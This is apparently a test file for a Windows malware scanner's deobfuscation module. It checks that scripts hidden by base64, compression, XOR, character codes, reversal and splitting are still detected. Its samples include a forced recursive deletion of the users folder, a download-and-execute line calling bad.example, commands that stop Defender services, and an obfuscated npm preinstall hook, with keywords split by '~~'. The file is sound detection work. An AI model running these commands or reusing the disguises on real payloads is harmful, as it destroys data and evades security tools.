# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Scripts that hide what they do. undisguise.py undoes the usual ways from the text alone, and what comes out is rated. The texts here
are rated in memory only. They are never written to a file and never run, their addresses cannot exist, and '~~' splits their
telling words; the disguises are put on while the test runs."""
import base64
import bz2
import gzip
import json
import lzma
import os
import random
import sys
import threading
import time
import unittest
import zlib
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from tests import _env                                                  # noqa: F401  (sets the data folder)
import engine as E
import protect as P
import syscheck as S
import undisguise as U
from tests.test_file_techniques import rate, why
from tests.test_running_code import plain

HARM = plain('Rem~~ove-Item -Path C:\\Us~~ers -Rec~~urse -Force; $k = "it\'s done"')       # stands for any harmful command
FINE = 'Get-ChildItem -Path C:\\Data -Recurse | Sort-Object Length; $k = "it\'s done"'       # what an ordinary script might say
RUN = plain('i~~ex ')
PS = plain('power~~shell -NoP -c ')
SHELL = plain('CreateObj~~ect("WScr~~ipt.Sh~~ell").R~~un ')
OPEN64 = '[Convert]::FromBase64String('
CALL = 'require("child_process").execSync('


def b64(x):
    return base64.b64encode(x if isinstance(x, bytes) else x.encode()).decode()


def q(t):
    return "'" + t.replace("'", "''") + "'"


def vq(t):
    return '"' + t.replace('"', '""') + '"'


def cut(t, n):
    return [t[i:i + n] for i in range(0, len(t), n)]


def raw(t):
    c = zlib.compressobj(9, zlib.DEFLATED, -15)
    return c.compress(t.encode()) + c.flush()


def python(t):
    return 'import os\nos.system(' + repr(PS + t) + ')'


# name: (kind of file, how the text t is hidden in it)
WAYS = {
    'base64 of UTF-16': ('ps1', lambda t: RUN + '([Text.Encoding]::Unicode.GetString(' + OPEN64 + q(b64(t.encode('utf-16-le'))) + ')))'),
    'base64 in a variable': ('ps1', lambda t: '$d=' + q(b64(t)) + '\n$x=[Text.Encoding]::UTF8.GetString(' + OPEN64 + '$d))\n' + RUN + '$x'),
    'base64 in pieces': ('ps1', lambda t: '$d=' + '+'.join(map(q, cut(b64(t), 20))) + '\n' + RUN + '([Text.Encoding]::UTF8.GetString(' + OPEN64 + '$d)))'),
    'gzip': ('ps1', lambda t: '$b=' + OPEN64 + q(b64(gzip.compress(t.encode()))) + ')'),
    'deflate': ('ps1', lambda t: '$b=' + OPEN64 + q(b64(raw(t))) + ')'),
    'backwards': ('ps1', lambda t: '$a=' + q(t[::-1]) + '.ToCharArray();[array]::Reverse($a);' + RUN + '(-join $a)'),
    'letters swapped': ('ps1', lambda t: RUN + '(' + q('~#'.join(cut(t, 4))) + ".Replace('~#',''))"),
    'letters swapped by -replace': ('ps1', lambda t: '$s=' + q('zQz'.join(cut(t, 3))) + '\n' + RUN + "($s -replace 'zQz','')"),
    'numbers': ('ps1', lambda t: RUN + '(-join((' + ','.join(str(ord(c)) for c in t) + ')|%{[char]$_}))'),
    'numbers with bars': ('ps1', lambda t: RUN + '(-join(' + q('|'.join(f'{ord(c):02}' for c in t)) + ".split('|')|%{[char][int]$_}))"),
    'numbers with a key': ('ps1', lambda t: RUN + '(-join((' + ','.join(str(ord(c) ^ 35) for c in t) + ')|%{[char]($_ -bxor 35)}))'),
    'hex': ('ps1', lambda t: '$h=' + q(t.encode().hex()) + '\n' + RUN + "(-join($h -split '(..)'|?{$_}|%{[char][convert]::ToInt32($_,16)}))"),
    'pieces in order': ('ps1', lambda t: RUN + '("{2}{0}{1}" -f ' + ','.join(map(q, (t[15:30], t[30:], t[:15]))) + ')'),
    'pieces in variables': ('ps1', lambda t: '\n'.join(f'$p{i}={q(x)}' for i, x in enumerate(cut(t, 9))) + '\n' + RUN + '(' + '+'.join(f'$p{i}' for i in range(len(cut(t, 9)))) + ')'),
    'pieces in a list': ('ps1', lambda t: RUN + '(@(' + ','.join(map(q, cut(t, 5))) + ") -join '')"),
    'names in a batch file': ('bat', lambda t: '@echo off\n' + '\n'.join(f'set "v{i}={x}"' for i, x in enumerate(cut(t, 7))) + '\n' + PS + '"' + ''.join(f'%v{i}%' for i in range(len(cut(t, 7)))) + '"'),
    'a script written line by line': ('bat', lambda t: '@echo off\n' + '\n'.join('echo ' + x + '>>%TEMP%\\a.txt' for x in t.split('; ')) + '\nren %TEMP%\\a.txt a.ps1'),
    'Chr()': ('vbs', lambda t: SHELL + '&'.join(f'Chr({ord(c)})' for c in PS + t)),
    'StrReverse': ('vbs', lambda t: SHELL + 'StrReverse(' + vq((PS + t)[::-1]) + ')'),
    'a string that grows': ('vbs', lambda t: 's=""\n' + '\n'.join('s = s & ' + vq(x) for x in cut(PS + t, 12)) + '\n' + SHELL + 's'),
    'character codes in JavaScript': ('js', lambda t: CALL + '"' + ''.join(f'\\x{ord(c):02x}' for c in PS + t) + '")'),
    'fromCharCode': ('js', lambda t: 'const s=String.fromCharCode(' + ','.join(str(ord(c)) for c in CALL + json.dumps(PS + t) + ')') + ');'),
    'Buffer': ('js', lambda t: CALL + 'Buffer.from("' + b64(PS + t) + '","base64").toString())'),
    'backwards in JavaScript': ('js', lambda t: CALL + json.dumps((PS + t)[::-1]) + '.split("").reverse().join(""))'),
    'base64 in Python': ('py', lambda t: 's=base64.b64decode("' + b64(python(t)) + '")'),
    'zlib in Python': ('py', lambda t: 's=zlib.decompress(base64.b64decode("' + b64(zlib.compress(python(t).encode())) + '"))'),
    'bytes in Python': ('py', lambda t: 's=zlib.decompress(' + repr(zlib.compress(python(t).encode())) + ')'),
    'bz2 in Python': ('py', lambda t: 's=bz2.decompress(base64.b64decode("' + b64(bz2.compress(python(t).encode())) + '"))'),
    'lzma in Python': ('py', lambda t: 's=lzma.decompress(base64.b64decode("' + b64(lzma.compress(python(t).encode())) + '"))'),
    'hex in Python': ('py', lambda t: 's=bytes.fromhex("' + python(t).encode().hex() + '")'),
    'base64 backwards in Python': ('py', lambda t: 's=base64.b64decode("' + b64(python(t))[::-1] + '"[::-1])'),
    'a word as the key': ('py', lambda t: 'k="sesame"\ns=bytes(c^ord(k[i%len(k)]) for i,c in enumerate(base64.b64decode("' + b64(bytes(c ^ b'sesame'[i % 6] for i, c in enumerate(python(t).encode()))) + '")))'),
}


class Disguises(unittest.TestCase):
    def test_every_way(self):
        for name, (kind, way) in WAYS.items():
            with self.subTest(name):
                r = rate('a.' + kind, way(HARM))
                self.assertIn(r['level'], ('high', 'critical'), why(r))
                self.assertTrue([1 for _, t, _ in r['reasons'] if 'folders of all users' in t], why(r))
                self.assertTrue([1 for _, t, _ in r['reasons'] if t.startswith('hides what it does')], why(r))

    def test_the_same_disguise_on_something_harmless(self):
        """Hiding a text is no harm by itself, and gives no points here. (Older rules can still say that a script is disguised.)"""
        for name, (kind, way) in WAYS.items():
            with self.subTest(name):
                r = rate('a.' + kind, way(FINE))
                self.assertFalse([t for _, t, _ in r['reasons'] if t.startswith('hides what it does') or 'folders of all' in t], why(r))

    def test_the_text_that_comes_out(self):
        for name, (kind, way) in WAYS.items():
            with self.subTest(name):
                found = [x for _, x in U.layers(way(FINE), kind)]
                want = 'Sort-Object Length'
                self.assertTrue([x for x in found if want in x], found[:3])

    def test_several_layers(self):
        t = HARM
        for name in ('base64 of UTF-16', 'gzip', 'backwards', 'numbers'):
            t = WAYS[name][1](t)
        r = rate('a.ps1', t)
        self.assertIn(r['level'], ('high', 'critical'), why(r))

    def test_no_end_of_layers(self):
        t = HARM
        for _ in range(12):
            t = WAYS['base64 of UTF-16'][1](t) if len(t) < 60_000 else WAYS['gzip'][1](t)
        self.assertLessEqual(len(U.layers(t, 'ps1')), U.LAYERS)

    def test_a_list_of_names_is_no_command(self):
        """pygments, which many programs bring along, knows the short names of PowerShell's commands to give them a colour."""
        names = plain('gu gv gwmi h history icm i~~ex ihy ii ipal ipcsv ipmo ipsn i~~rm ise iwmi i~~wr kill lp ls man md measure')
        lines = [names[:60], names[60:]] if names[60] == ' ' else [names[:names.index(' ', 60) + 1], names[names.index(' ', 60) + 1:]]
        for name, text in (('a.py', 'NAMES = (\n    ' + '\n    '.join(map(repr, lines)) + ').split()'), ('a.ps1', '$names = ' + '+'.join(map(q, lines)))):
            with self.subTest(name):
                r = rate(name, text)
                self.assertEqual(r['level'], 'low', why(r))
                self.assertFalse([t for _, t, _ in r['reasons'] if t.startswith('hides what it does')], why(r))

    def test_a_command_behind_such_a_list_still_counts(self):
        names = 'gu gv gwmi h history icm ihy ii ipal ipcsv ipmo ipsn ise iwmi kill lp ls man md measure'
        fetch = plain('i~~ex (New-Object Net.WebCl~~ient).Downl~~oadString("http://bad.example/a.p~~s1")')
        for text in (names + '\n' + fetch, names + '; ' + fetch, 'echo ' + names + ' | ' + fetch, "$a='" + names + "'; " + fetch):
            with self.subTest(text[-150:-90]):
                r = rate('a.ps1', text)
                self.assertNotEqual(r['level'], 'low', why(r))

    def test_short_commands_line_by_line_are_no_list(self):
        text = '\n'.join(['net st~~op Win~~Defend', 'net st~~op WdNis~~Svc', 'net st~~op Sen~~se'] * 6)
        r = rate('a.ps1', WAYS['base64 in a variable'][1](plain(text)))
        self.assertIn(r['level'], ('high', 'critical'), why(r))

    def test_a_batch_file_that_picks_letters(self):
        t = U.batch('@echo off\nset x=abcdefghij\necho %x:~2,3%%x:~-1%\necho %comspec:~0,1%:\\\nset "y=aZbZc"\necho %y:Z=%\necho %unknown%')
        self.assertIn('echo cdej\n', t)
        self.assertIn('echo C:\\\n', t)
        self.assertIn('echo abc\n', t)
        self.assertIn('%unknown%', t)

    def test_inside_another_file_and_a_macro(self):
        way = WAYS['base64 of UTF-16'][1]
        r = rate('package.json', json.dumps({'scripts': {'preinstall': PS + way(HARM)}}))
        self.assertIn(r['level'], ('high', 'critical'), why(r))
        with mock.patch.object(E, 'vba_text', return_value='Attribute VB_Name = "A"\nSub A()\n' + WAYS['StrReverse'][1](HARM) + '\nEnd Sub'):
            r = E.new_result('C:\\x\\a.doc')
            E.analyze_ole(r, b'_VBA_PROJECT', 'a.doc', E.new_ctx())
        self.assertTrue([1 for _, t, _ in r['reasons'] if 'folders of all users' in t], r['reasons'])


class Downloads(unittest.TestCase):
    """A download from a maker's own site is an everyday thing. What stands beside it is not excused by it."""
    FETCH = plain('Invoke-WebReq~~uest https://aka.ms/tool.exe -OutFile a.exe; Start-Pro~~cess a.exe')

    def test_only_the_download_is_let_go(self):
        r = rate('package.json', json.dumps({'scripts': {'install': PS + self.FETCH}}))
        self.assertEqual(r['level'], 'low', why(r))
        r = rate('package.json', json.dumps({'scripts': {'install': PS + self.FETCH + '; ' + HARM.split(';')[0]}}))
        self.assertIn(r['level'], ('high', 'critical'), why(r))


def quoted(t):
    return '"' + t.replace('"', '\\"') + '"'


def packed(t):
    return 'import base64;ex' + "ec(base64.b64decode('" + b64(python(t)) + "'))"


class CommandLines(unittest.TestCase):
    """Code that a program is given on its own command line, plain or hidden."""
    LINES = {
        'python': ('python.exe', lambda t: 'python -c ' + quoted(python(t))),
        'python, encoded': ('python.exe', lambda t: '"C:\\Program Files\\Python\\python.exe" -I -W ignore -c ' + quoted(packed(t))),
        'py': ('py.exe', lambda t: 'py -3 -c ' + quoted(packed(t))),
        'node': ('node.exe', lambda t: 'node -e ' + quoted(CALL.replace('"', "'") + 'Buffer.from(' + repr(b64(PS + t)) + ",'base64').toString())")),
        'mshta': (plain('msh~~ta.exe'), lambda t: plain('msh~~ta "vbscr~~ipt:') + SHELL.replace('"', '""') + 'StrReverse(' + vq((PS + t)[::-1]).replace('"', '""') + ')(window.close)"'),
        'PowerShell': ('powershell.exe', lambda t: PS + quoted(WAYS['backwards'][1](t))),
        'PowerShell, numbers': ('powershell.exe', lambda t: PS + quoted(WAYS['numbers'][1](t))),
        'cmd': ('cmd.exe', lambda t: 'cmd /v:on /c "' + '&&'.join(f'set v{i}={x}' for i, x in enumerate(cut(t.split(';')[0], 9))) + '&&' + PS
                + ''.join(f'!v{i}!' for i in range(len(cut(t.split(';')[0], 9)))) + '"'),
    }

    def check(self, name, cmd):
        folder = os.path.join(S.WINDIR, 'System32', *(('WindowsPowerShell', 'v1.0') if name.startswith('power') else ()))
        return S.check_process({'pid': 99999, 'ppid': 1, 'name': name, 'path': os.path.join(folder, name), 'cmd': cmd, 'vars': {}}, {})

    def test_what_it_does_is_found(self):
        for kind, (name, line) in self.LINES.items():
            with self.subTest(kind):
                f = self.check(name, line(HARM))
                self.assertTrue(f and [w for w in f[0]['why'] if 'folders of all users' in w], f)
                self.assertIn(f[0]['level'], ('high', 'critical'))

    def test_the_same_with_something_harmless(self):
        for kind, (name, line) in self.LINES.items():
            with self.subTest(kind):
                self.assertEqual(self.check(name, line(FINE)), [])

    def test_everyday_code_of_a_developer(self):
        for name, cmd in (('python.exe', 'python -c "import sys; print(sys.version)"'), ('python.exe', 'python -m pip install requests'),
                          ('python.exe', 'python build.py -c "' + HARM.replace('"', "'") + '"'), ('node.exe', 'node -p "process.versions.node"'),
                          ('python.exe', 'python -c "import subprocess; subprocess.run([\'git\', \'status\'])"')):
            with self.subTest(cmd[:40]):
                self.assertEqual(self.check(name, cmd), [])

    def test_the_code_on_a_line(self):
        for cmd, want in (('python -c "print(1)" x', [('py', 'print(1)')]), ('python3.13.exe -Ic print(1)', [('py', 'print(1)')]), ('python a.py -c x', []),
                          ('node --eval=1+1', [('js', '1+1')]), ('node -r x.js -e "a(\\"b.exe\\")"', [('js', 'a("b.exe")')]), ('python -c', []), ('', []), ('"', []),
                          ('cmd /c python -c "1"', [('bat', 'python -c "1"'), ('py', '1')]), ('notepad a.txt', []), ('java -jar a.jar', [])):
            with self.subTest(cmd):
                self.assertEqual(S.code_on_line(cmd), want)

    def test_a_stored_command(self):
        r = E.new_result('cmd')
        S.rate_command(r, self.LINES['python, encoded'][1](HARM))
        self.assertIn(r['level'], ('high', 'critical'))
        level, reason = S.runbox_risk(plain('cmd /c ') + self.LINES['py'][1](HARM))
        self.assertIn('folders of all users', reason)
        self.assertEqual(level, 'critical')

    def test_the_monitor_hands_it_on(self):
        w = P.CommandWatch(lambda: True, threading.Event())
        rows = iter([(), (1, 2)])
        w.pids = lambda: next(rows)
        me = {pid: {'pid': pid, 'ppid': 0, 'name': 'python.exe', 'path': 'C:\\P\\python.exe', 'cmd': cmd, 'born': pid}
              for pid, cmd in ((1, 'python -c "print(1)"'), (2, 'python a.py'))}
        with mock.patch.object(S, 'proc_facts', me.get), mock.patch.object(S, 'proc_parents', return_value={}):
            w.look()
            w.look()
        self.assertEqual([p['pid'] for p, _ in w.take()], [1])

    def test_no_line_can_hold_it_up(self):
        for piece in ('"', '\\"', '""', "'a'+", 'a ', '-c ', '&', 'set a=%a%%a%&', 'python -c ', 'cmd /c ', '1,', "\\'", ' -W'):
            for start in ('python -c "', 'python ', 'cmd /c "', PS + '"', plain('msh~~ta vbscr~~ipt:'), 'node -e '):
                with self.subTest(piece, start=start):
                    t = time.perf_counter()
                    S.rate_command(E.new_result('cmd'), start + piece * (32_000 // len(piece)))
                    self.assertLess(time.perf_counter() - t, 3)


class Limits(unittest.TestCase):
    def test_damaged_data(self):
        for name, (kind, way) in WAYS.items():
            t = way(HARM)
            for x in (t[:len(t) // 2], t[len(t) // 2:], t.replace('=', ''), t[:len(t) // 2] + '\0\ufffd' + t[len(t) // 2:]):
                U.layers(x, kind)

    def test_a_key_with_a_nought_in_front(self):
        """Python refuses to read 05 as a number, and the whole check of the script broke off there."""
        t = WAYS['numbers with a key'][1](HARM)
        self.assertIn(rate('a.ps1', t.replace(' 35}', ' 035}').replace(' 35)', ' 035)'))['level'], ('high', 'critical'))

    ODD = ['05', '0x', '0x0', '999999', '{99}', '{0}', '%', '\\', '\\u{ffffffff}', '\\x4', '"', "'", '`', '\0', '\ud800', '\U0001f600', ',', '+', '&h', '&hffff',
           plain('[ch~~ar]0'), plain('[ch~~ar]1114112'), '@"\n', '\n"@', '-f ', '%a:~-9,-9%', '%a:b=%', '^ 000', '=', '\n', ' ', '\u0663', '\u00b2']

    def damaged(self, dice, text):
        for _ in range(dice.randint(1, 5)):
            i = dice.randrange(len(text) + 1)
            text = text[:i] + dice.choice(self.ODD) * dice.choice((1, 1, 3)) + text[i + dice.choice((0, 0, 1, 5)):]
        return text

    def test_scripts_with_random_damage(self):
        dice = random.Random(3)
        for name, (kind, way) in WAYS.items():
            for _ in range(25):
                x = self.damaged(dice, way(HARM))
                with self.subTest(name, x=ascii(x)[:300]):
                    U.layers(x, kind)

    def test_something_that_unpacks_to_a_great_deal(self):
        big = zlib.compress(b'echo hello\n' * 20_000_000, 9)
        text = '\n'.join('$a%d=' % i + q(b64(big)) for i in range(20))
        t = time.perf_counter()
        found = U.layers(text, 'ps1')
        self.assertLess(time.perf_counter() - t, 5)
        self.assertLessEqual(max(len(x) for _, x in found), U.LAYER)
        self.assertLess(sum(len(x) for _, x in found), U.ROOM + U.LAYER)

    def test_no_text_can_hold_it_up(self):
        pieces = ["'", '"', "''", "'a'+", "'a',", '"a"&', '"\\', '\\x41', '"\\x41', 'a+', '$a+$b+', "$a='b'\n", "$a+='b'\n", '1,', '65,', '65|', '0x41,', '%41', 'chr(65)&', '[char]65+', '@"\n', "@'\n",
                  '%a%', 'set a=%a%%a%\n', 'set "a=b"\n%a:b=bb%\n', '%comspec:~1,2%', 'echo a>>b\n', 'replace(', ".replace('a','b')", '-replace ', '"{0}{1}" -f ', '{0}', '-bxor 1 ', '^ 1 % ', 'reverse ', 'QUJD', '414243',
                  "'QUJDREVGR0hJSktMTU5P'\n", "'QUJD' -bxor 7 % reverse\n", ' ', '\n', '+ ', ', ']
        slow = []
        for piece in pieces:
            for size, kinds in ((290_000, ('ps1', 'bat', 'py')), (2_000_000, ('js',))):
                text = (piece * (size // len(piece) + 1))[:size]
                for kind in kinds:
                    t = time.perf_counter()
                    U.layers(text, kind)
                    t = time.perf_counter() - t
                    if t > 3:
                        slow.append((piece, kind, round(t, 1)))
        self.assertEqual(slow, [])

    def test_it_stops_when_the_time_is_up(self):
        text = '\n'.join('$a%d=' % i + q(b64('echo %d ' % i * 500)) for i in range(250))
        t = time.perf_counter()
        U.layers(text, 'ps1', time.time() - 1)
        self.assertLess(time.perf_counter() - t, 1)


if __name__ == '__main__':
    unittest.main()
